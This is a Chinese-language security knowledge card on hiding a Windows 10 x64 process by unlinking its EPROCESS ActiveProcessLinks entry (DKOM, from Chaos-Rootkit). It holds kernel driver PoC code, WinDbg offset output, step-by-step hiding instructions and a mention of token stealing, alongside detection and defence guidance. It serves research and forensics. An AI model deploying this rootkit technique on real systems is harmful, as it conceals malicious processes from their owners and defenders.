---
id: code-analysis-reverse-windows-x64-dkom-activeprocesslinks-unlink-null-pspdeleteprocess
title: Windows 10 x64 DKOM 隐藏进程：EPROCESS+0x448 ActiveProcessLinks 摘链、PsLookupProcessByProcessId 定位与摘链后置 NULL 防 PspDeleteProcess 蓝屏
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: x64-dkom-activeprocesslinks-unlink-null-pspdeleteprocess
aliases:
- Chaos-Rootkit 进程隐藏
- ActiveProcessLinks 0x448
- Windows 10 DKOM
- 摘链隐藏 notepad
- PspDeleteProcess 蓝屏规避
- RemoveEntryList 隐藏进程
tags:
- reverse
- windows
- x64
- rootkit
- dkom
- eprocess
- activeprocesslinks
- hide-process
- kernel
- chaos-rootkit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V720
  verified_at: '2026-11-14T03:19:48+08:00'
  notes: 已对照原文与16张截图核对：_EPROCESS 0x438/0x440/0x448/0x458/0x5a8、notepad Flink/Blink 与 svchost/UserOOBEBroker 还原、!process、摘链与置NULL代码（图07原为__leave已按图修正PoC）、eq校验、任务管理器隐藏效果、DeviceIoControl与Token替换均吻合。dedup边界：与ARM64卡确为同一DKOM摘链技术族，但架构/偏移/入口不同，且本卡独有的摘链后置NULL防PspDeleteProcess蓝屏细节在ARM64卡中不存在，append_scenario成立，保留两卡。未编译运行驱动
---

## 一句话结论

DKOM 隐藏进程的核心是把目标进程的 `EPROCESS.ActiveProcessLinks` 从 `PsActiveProcessHead` 双向循环链表中摘除：Windows 10 x64 上该字段位于 `EPROCESS+0x448`（`Flink`/`Blink` 在 +0x448/+0x450），用 `PsLookupProcessByProcessId` 拿到 EPROCESS 后，在 push lock 保护下校验 `plist->Flink->Blink == plist`、`plist->Blink->Flink == plist`，执行 `plist->Flink->Blink = plist->Blink; plist->Blink->Flink = plist->Flink` 让前后进程互相指向，再把目标自身的 `Flink/Blink` 置 NULL，避免进程退出时 `PspDeleteProcess` 按残留链表操作导致蓝屏。完成后 notepad 仍在运行但任务管理器看不到它。

## 原理

- **进程链表**：Windows 用内嵌在每个 `_EPROCESS` 中的 `_LIST_ENTRY ActiveProcessLinks` 把所有活动进程挂在以 `PsActiveProcessHead` 为头的双向循环链表上；`Flink` 指向下一个 entry（下一个进程），`Blink` 指向前一个 entry（上一个进程），表头/空表时指回自身。任务管理器、`pslist`、`ZwQuerySystemInformation(SystemProcessInformation)` 都基于这条链表枚举进程。
- **摘链**：要隐藏进程 B，只需让 B 的前驱 A 的 `Flink` 指向 B 的后继 C，让 C 的 `Blink` 指向 A；B 的对象、线程、句柄和内存都还在，进程继续运行，但从链表视图消失。
- **x64 偏移**：原文 Windows 10 x64 上 `dt nt!_EPROCESS` 显示 `ProcessLock +0x438`、`UniqueProcessId +0x440`、`ActiveProcessLinks +0x448`、`RundownProtect +0x458`、`ImageFileName +0x5a8`（windbg 中通过 `dq <eprocess>+0x448 L2` 取 Flink/Blink，再用 `-0x448+0x5a8` 还原相邻进程名验证）。偏移随 Windows 版本/补丁变了就要重算，不能照搬其他构建。
- **安全性检查**：原文代码先判断 `plist->Flink == NULL || plist->Blink == NULL`（已摘链/异常对象直接跳过），再检查 `plist->Flink->Blink == plist && plist->Blink->Flink == plist`（双向一致性，防止破坏其他结构），不一致就报错返回；然后用 push lock 保护整个摘链过程。
- **置 NULL 的原因**：摘链后目标进程的 ActiveProcessLinks 仍保存原前后指针，进程退出时 `PspDeleteProcess` 等路径可能再次操作这条（已不属于链表的）链表项；原文经验是把 `plist->Flink` 与 `plist->Blink` 置 NULL，并在入口判空跳过，避免在结构中找不到目标时触发 BSOD。
- **为什么有效/局限**：基于链表的枚举看不到进程；但 `psscan` 直接扫 `EPROCESS` 池、`PspCidTable`/句柄枚举、内核回调/ETW 仍能发现。PatchGuard 会定期检查部分内核结构，研究环境需关闭 PatchGuard/DSE/Secure Boot；HVCI 也可能影响内核写。
- **配套提权**：Chaos-Rootkit 还在驱动里用 PID 找到目标 `_EPROCESS`，把其 Token 指针替换为系统进程的 Token，使目标进程获得 SYSTEM 权限（原文只简述，属于常见 token stealing）。

## 触发条件

- Windows 10 x64（或偏移匹配的构建），能加载/执行 Ring0 驱动；调试或研究环境需关闭 PatchGuard、驱动签名强制与 Secure Boot，或具备绕过。
- 已知目标构建的 `ActiveProcessLinks`/`ImageFileName`/`Token` 偏移，并有权限调用 `PsLookupProcessByProcessId` 等内核 API。
- 目标进程处于活动进程链表中且 EPROCESS 有效；驱动可读写内核内存。
- 仅用于授权研究/取证/红队环境，不要在未授权主机上使用。

## 利用步骤

1. 在目标构建用 WinDbg 执行 `dt nt!_EPROCESS`，确认 `UniqueProcessId`、`ActiveProcessLinks`、`ImageFileName` 偏移（原文 Win10 x64：0x440/0x448/0x5a8）；用 `!process` 找到目标进程与相邻进程。
2. 驱动中 `PsLookupProcessByProcessId(pid, &process)` 取目标 EPROCESS；`plist = (PLIST_ENTRY)((char*)process + 0x448)`。
3. 获取 push lock（`ExAcquirePushLockExclusive`），先判空并校验 `plist->Flink->Blink == plist` 与 `plist->Blink->Flink == plist`，不一致则放弃。
4. 摘链：`plist->Flink->Blink = plist->Blink;`、`plist->Blink->Flink = plist->Flink;`。
5. 将 `plist->Flink = NULL; plist->Blink = NULL;` 避免进程退出时 PspDeleteProcess 再次操作残留链表项；释放 push lock。
6. 用 `!process`/任务管理器验证目标仍在运行但不再出现在进程列表；用 `psscan` 或直接扫描 EPROCESS 验证仍可发现（交叉视图）。
7. 清理时恢复链表（重新插回或恢复原 Flink/Blink），并注意 IRQL 与并发。

## PoC

原文驱动隐藏逻辑（x64，Win10，偏移 0x448）：

```c
NTSTATUS ret = PsLookupProcessByProcessId((HANDLE)pid, (PEPROCESS *)&process);
if (ret != STATUS_SUCCESS) { /* STATUS_INVALID_PARAMETER / STATUS_INVALID_CID */ return -1; }

plist = (PLIST_ENTRY)((char *)process + 0x448);

ExAcquirePushLockExclusive(&plock);

if (plist->Flink == NULL || plist->Blink == NULL) {
    ExReleasePushLockExclusive(&plock);
    __leave;
}

if (plist->Flink->Blink != plist || plist->Blink->Flink != plist) {
    ExReleasePushLockExclusive(&plock);
    DbgPrint("Error: Inconsistent Flink and Blink pointers.\n");
    return -1;
}

plist->Flink->Blink = plist->Blink;
plist->Blink->Flink = plist->Flink;

plist->Flink = NULL;
plist->Blink = NULL;

ExReleasePushLockExclusive(&plock);
```

WinDbg 偏移/验证（原文）：

```text
0: kd> dt nt!_EPROCESS
+0x438 ProcessLock
+0x440 UniqueProcessId
+0x448 ActiveProcessLinks : _LIST_ENTRY
+0x458 RundownProtect
...
0: kd> dq ffff898a86e06080+448 L2
ffff898a`86e064c8  ffff898a`86e144c8  ffff898a`86e084c8
# 用 -0x448+0x5a8 还原相邻进程名：svchost.exe / UserOOBEBroker.exe
```

效果：notepad 进程仍在，任务管理器不显示（原文截图）。

## 变体与关联

- **架构/版本变体**：[[code-analysis-reverse-windows-arm64-dkom-activeprocesslinks-hide-process]] 给出 Windows on ARM64 的 0x400/0x560 偏移与同类摘链代码；本卡是 Win10 x64 0x448 版本，并补充 push lock、双向一致性校验与摘链后置 NULL 防蓝屏的工程细节。
- **token 窃取**：[[binary-pwn-kernel-windows-shellcode-token-steal-eprocess]] 与 Chaos-Rootkit 的提权部分同源（遍历 EPROCESS/替换 Token）。
- **枚举与检测**：[[code-analysis-reverse-windows-kernel-process-enumerate-four-ways]]、[[defense-forensics-pslist-psscan-hidden-terminated-process-diff]]。
- **边界**：PatchGuard/KPP、HVCI、DSE 会阻止或回滚；不同 Windows 构建偏移不同；摘链后进程退出可能出现清理异常，置 NULL 是原文经验，仍建议在隔离环境验证。

## 检测与防御

- 交叉视图：对比走 ActiveProcessLinks 的枚举（pslist/任务管理器）与 psscan/EPROCESS 内存扫描/PspCidTable 枚举，出现“psscan 有、pslist 无”的进程即疑似 DKOM。
- 链表完整性：校验 `ActiveProcessLinks` 双向一致性与链表长度/句柄计数，监控内核写 `EPROCESS+offset` 附近的可疑驱动。
- 防护：启用 PatchGuard/KPP、HVCI、Secure Boot、DSE 与易受攻击驱动阻止列表；限制未签名驱动加载；EDR 用内核回调/ETW 监控进程创建退出，不依赖单一链表视图。
- 响应：内存取证用交叉视图定位隐藏进程，提取 EPROCESS/句柄/线程；重启与驱动排查清除 rootkit。
